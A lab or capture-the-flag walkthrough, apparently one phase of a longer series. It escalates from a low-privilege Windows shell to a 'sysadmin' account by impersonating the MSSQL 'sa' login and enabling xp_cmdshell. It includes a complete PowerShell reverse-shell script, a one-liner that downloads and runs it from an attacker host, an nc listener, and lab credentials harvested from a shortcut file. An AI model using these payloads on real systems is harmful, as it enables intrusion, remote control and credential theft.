# Phase 6 — MSSQL Impersonation → sysadmin

## 1. Confirming MSSQL and local reachability

With a shell as `fred.green` (low-privilege, no useful group membership or privileges — see
`04-initial-access.md`),

> Found the local SQL instance

```powershell
evil-winrm-py PS C:\> dir


    Directory: C:\


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         5/21/2026  10:00 AM                HR
d-----         12/9/2026  10:00 PM                IT
d-----          5/8/2021   1:20 AM                PerfLogs
d-r---         8/30/2026  12:18 PM                Program Files
d-----         5/21/2026  11:18 AM                Program Files (x86)
d-----         5/21/2026  11:01 AM                SQL2025
d-r---         5/22/2026   9:36 AM                Users
d-----         8/30/2026  12:26 PM                Windows
```

In `05-privesc-mssql.md` Confirmed `sqlcmd.exe` is installed on the box (`C:\Program Files\Microsoft SQL Server\...`)

## 2. Connecting — SQL auth failed, Windows auth worked

```powershell
sqlcmd -S 127.0.0.1 -U fred.green -P '7ERRI9Q0YEfvJYF' -C
# -> Login failed for user 'fred.green'
```

`fred.green` is a Windows account, not a SQL login -- SQL authentication (`-U`/`-P`) doesn't apply.
Switched to a trusted (Windows) connection instead, reusing the current shell's identity:

```powershell
sqlcmd -S 127.0.0.1 -E -C -Q "SELECT SYSTEM_USER"
```

**Result:** `WIN-0MTGMLVOBBO\fred.green` -- confirms the connection and identity.

**Note on `-C`:** required because ODBC Driver 18 validates the server's TLS certificate by
default; `-C` tells it to trust the (self-signed, lab) cert without validation.

**Note on `-Q` vs interactive mode:** running `sqlcmd` with no query argument drops into an interactive `1>` prompt, which doesn't work reliably piped through a remote WinRM session (no
visible output, appears to hang). Using `-Q "<query>"` runs one query and exits immediately --much more reliable here.

The trade-off: **each `-Q` call is a brand-new connection**, so
anything that needs to persist across statements (like an elevated `EXECUTE AS` context) must be
chained in a single `-Q` call with semicolons, not split across multiple calls.

## 3. Checking for impersonation rights

```powershell
sqlcmd -S 127.0.0.1 -E -C -Q "SELECT a.name AS principal_name, b.name AS impersonatable_login FROM sys.server_permissions p JOIN sys.server_principals a ON p.grantee_principal_id = a.principal_id JOIN sys.server_principals b ON p.grantor_principal_id = b.principal_id WHERE p.permission_name = 'IMPERSONATE'"
```

**Result:**

```
principal_name               impersonatable_login
WIN-0MTGMLVOBBO\fred.green   sa
```

`fred.green` can impersonate the `sa` login -- a classic MSSQL misconfiguration (IMPERSONATE
granted too broadly) and the actual privilege escalation primitive for this box.

## 4. Elevating and enabling xp_cmdshell

```powershell
sqlcmd -S 127.0.0.1 -E -C -Q "EXECUTE AS LOGIN = 'sa'; SELECT SYSTEM_USER"
# -> sa   (confirms impersonation works)

# Enabling xp_cmdshell as sa
sqlcmd -S 127.0.0.1 -E -C -Q "EXECUTE AS LOGIN = 'sa'; EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;"
```

```powershell
sqlcmd -S 127.0.0.1 -E -C -Q "EXECUTE AS LOGIN = 'sa'; EXEC xp_cmdshell 'whoami'"
```

**Result:** `win-0mtgmlvobbo\sysadmin` this is the privesc confirmation: the SQL service runs as sysadmin, so xp_cmdshell executes as that account, not as sa or fred.green.

This was the key discovery -- `xp_cmdshell` runs as the actual **`sysadmin` Windows user account**
on this box (not a generic service account like `NT SERVICE\MSSQLSERVER`, which is what you'd
more commonly expect). Command execution here is effectively a shell as the target account
itself.

## 5. Getting an interactive shell (instead of fighting one-liner xp_cmdshell calls)

Chaining complex PowerShell reverse-shell one-liners through `sqlcmd -Q` broke repeatedly due to nested quoting across four layers (PowerShell -> sqlcmd -> xp_cmdshell -> inner PowerShell) -- not worth fighting.

**Fix: host the reverse-shell payload as a file and have the target download + execute it, cutting the quoting down to one layer.**

_Note if port 4444 and 8000 is not enabled on your machine enable them temporarily_

On Ubuntu:

> 1. Create the reverse shell script on Ubuntu

```bash
cat > shell.ps1 << 'EOF'
$client = New-Object System.Net.Sockets.TCPClient('10.200.135.155',4444)
$stream = $client.GetStream()
[byte[]]$bytes = 0..65535|%{0}
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
    $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i)
    $sendback = (iex $data 2>&1 | Out-String )
    $sendback2 = $sendback + 'PS ' + (pwd).Path + '> '
    $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2)
    $stream.Write($sendbyte,0,$sendbyte.Length)
    $stream.Flush()
}
$client.Close()
EOF
```

> 2. Then host it

```bash
cd /path/to/shell.ps1
python3 -m http.server 8000
```

> 3. From evil-winrm, trigger a simple one-liner that just downloads and runs it.

```bash
@"
EXECUTE AS LOGIN = 'sa';
EXEC xp_cmdshell 'powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString(''http://10.200.135.155:8000/shell.ps1'')"';
"@ | Out-File -Encoding ASCII C:\Users\fred.green\Documents\run.sql
```

> 4. Start listener in a separate terminal in your machine not in winrm

```bash
# separate terminal
nc -lvnp 4444
```

_Note: Make sure your nc -lvnp 4444 listener and python3 -m http.server 8000 are both still running on Ubuntu_

Even this had a quoting snag when passed through `sqlcmd -Q` directly -- **the final working fix
was to write the whole T-SQL command to a `.sql` file on the target and run it with `-i` instead
of `-Q`**, which avoids native-exe argument parsing entirely:

```powershell
@"
EXECUTE AS LOGIN = 'sa';
EXEC xp_cmdshell 'powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString(''http://10.200.135.155:8000/shell.ps1'')"';
"@ | Out-File -Encoding ASCII C:\Users\fred.green\Documents\run.sql

sqlcmd -S 127.0.0.1 -E -C -i C:\Users\fred.green\Documents\run.sql
```

Confirmed on the Ubuntu side: the target pulled the payload (`GET /shell.ps1 -> 200`) and the
netcat listener caught the callback. `whoami` inside that shell returned:

```
win-0mtgmlvobbo\sysadmin
```

## 6. Finding the credential -- same pattern as the rest of the box

With a real interactive shell as `sysadmin`:

```powershell
dir C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents
```

```
Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         5/22/2026   9:32 AM           1500 ssh.lnk
```

`Desktop` was empty -- `Documents` is where the lead was.

`.lnk` files are a binary shortcut format -- reading them with `Get-Content`/`Select-String`
produces unreadable binary noise. The clean way to extract a shortcut's actual target and
arguments is via the `WScript.Shell` COM object:

```powershell
$sh = New-Object -ComObject WScript.Shell
$shortcut = $sh.CreateShortcut("C:\Users\sysadmin.WIN-0MTGMLVOBBO\Documents\ssh.lnk")
$shortcut.TargetPath
$shortcut.Arguments
```

**Result:**

```
TargetPath: C:\Windows\System32\OpenSSH\ssh.exe
Arguments:  admin@10.0.0.1 -p RRxcgEJSpZPnQAR90
```

The `-p` flag here is SSH's actual port flag, which doesn't take a password -- the shortcut's
author almost certainly meant to pass this as a password (as with `sshpass -p`) and mistyped the
argument. That mistake is what leaked the credential into a plain shortcut field instead of
somewhere properly secured.

## 7. Independent verification -- do not trust a found string blindly

A string sitting in a `.lnk` file isn't proof by itself -- it needed to be tested against a fresh
authentication, independent of the shell session it was found in:

```bash
nxc smb 10.0.26.184 -u sysadmin -p 'RRxcgEJSpZPnQAR90'
```

**Result:**

```
[+] WIN-0MTGMLVOBBO\sysadmin:RRxcgEJSpZPnQAR90
```

Confirmed, independently authenticated.

---

## Flag

```
sysadmin:RRxcgEJSpZPnQAR90
```

---
